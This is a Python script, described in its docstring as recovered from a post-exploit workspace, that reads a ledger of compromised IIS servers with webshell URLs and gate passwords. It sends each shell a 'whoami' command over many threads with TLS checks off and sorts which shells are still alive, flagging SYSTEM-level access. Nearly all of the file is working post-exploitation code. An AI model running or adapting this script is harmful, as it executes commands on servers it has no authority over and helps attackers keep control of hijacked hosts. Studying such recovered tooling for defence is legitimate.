#!/usr/bin/env python3
"""Batch-check installed IIS webshell endpoints from credentials.txt.

Classifies each HTTP response for operator review (ALIVE, ALIVE-REDIR, DEAD-*).
Recovered from an exposed NemesIIS post-exploit workspace (CVE-2026-142748).
"""

import json
import re
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlencode, urlsplit, urlunsplit

import requests

LEDGER_DEFAULT = "credentials.txt"
OUT_DEFAULT = "vps_result.json"

IDENT_RE = re.compile(
    r"(?i)(IIS APPPOOL\\[^\s]+|NT AUTHORITY\\[^\s]+)\s+isSystem=(True|False)"
)
REDIR_MARK = "Object moved"

STATUS_ALIVE = "ALIVE"
STATUS_ALIVE_REDIR = "ALIVE-REDIR"
STATUS_ALIVE_UNSURE = "ALIVE?"
STATUS_DEAD_EMPTY = "DEAD-EMPTY"
STATUS_DEAD_404 = "DEAD-404"
STATUS_DEAD_500 = "DEAD-500"
STATUS_DEAD_503 = "DEAD-503"


def parse_ledger(path):
    """Extract host, shell path, url, gate password, and check labels."""
    rows = []
    with open(path, encoding="utf-8", errors="replace") as fh:
        for line in fh:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            if "|" not in line:
                continue
            parts = [p.strip() for p in line.split("|")]
            if len(parts) < 3:
                continue
            host, shell_url, pw = parts[0], parts[1], parts[2]
            label = parts[3] if len(parts) > 3 else ""
            rows.append(
                {
                    "host": host,
                    "path": urlsplit(shell_url).path,
                    "url": shell_url,
                    "pw": pw,
                    "label": label,
                }
            )
    return rows


def classify_response(code, body):
    text = body if isinstance(body, str) else body.decode("utf-8", "replace")
    snippet = text[:70]
    if REDIR_MARK in text:
        return STATUS_ALIVE_REDIR, snippet
    ident = IDENT_RE.search(text)
    if ident:
        return STATUS_ALIVE, ident.group(0)[:70]
    if not text.strip():
        return STATUS_DEAD_EMPTY, snippet
    code_s = str(code)
    if code_s == "404":
        return STATUS_DEAD_404, snippet
    if code_s == "500":
        return STATUS_DEAD_500, snippet
    if code_s == "503":
        return STATUS_DEAD_503, snippet
    if ident is None and text.strip():
        return STATUS_ALIVE_UNSURE, snippet
    return STATUS_DEAD_EMPTY, snippet


def probe_row(row, session, timeout=25):
    url = row["url"]
    parts = urlsplit(url)
    query = urlencode({"pw": row["pw"], "cmd": "whoami"})
    target = urlunsplit((parts.scheme, parts.netloc, parts.path, query, parts.fragment))
    try:
        resp = session.get(target, timeout=timeout, verify=False)
        status, snippet = classify_response(resp.status_code, resp.text)
        return {
            "status": status,
            "code": str(resp.status_code),
            "host": row["host"],
            "path": row["path"],
            "url": row["url"],
            "pw": row["pw"],
            "snippet": snippet,
        }
    except requests.RequestException:
        return {
            "status": STATUS_DEAD_EMPTY,
            "code": "000",
            "host": row["host"],
            "path": row["path"],
            "url": row["url"],
            "pw": row["pw"],
            "snippet": "",
        }


def main():
    ledger = sys.argv[1] if len(sys.argv) > 1 else LEDGER_DEFAULT
    out_path = sys.argv[2] if len(sys.argv) > 2 else OUT_DEFAULT
    rows = parse_ledger(ledger)
    session = requests.Session()
    session.headers["User-Agent"] = "Mozilla/5.0 (compatible; shell-audit/1.0)"

    results = []
    with ThreadPoolExecutor(max_workers=16) as pool:
        futures = [pool.submit(probe_row, row, session) for row in rows]
        for fut in as_completed(futures):
            results.append(fut.result())

    with open(out_path, "w", encoding="utf-8") as out:
        json.dump(results, out, indent=2)


if __name__ == "__main__":
    main()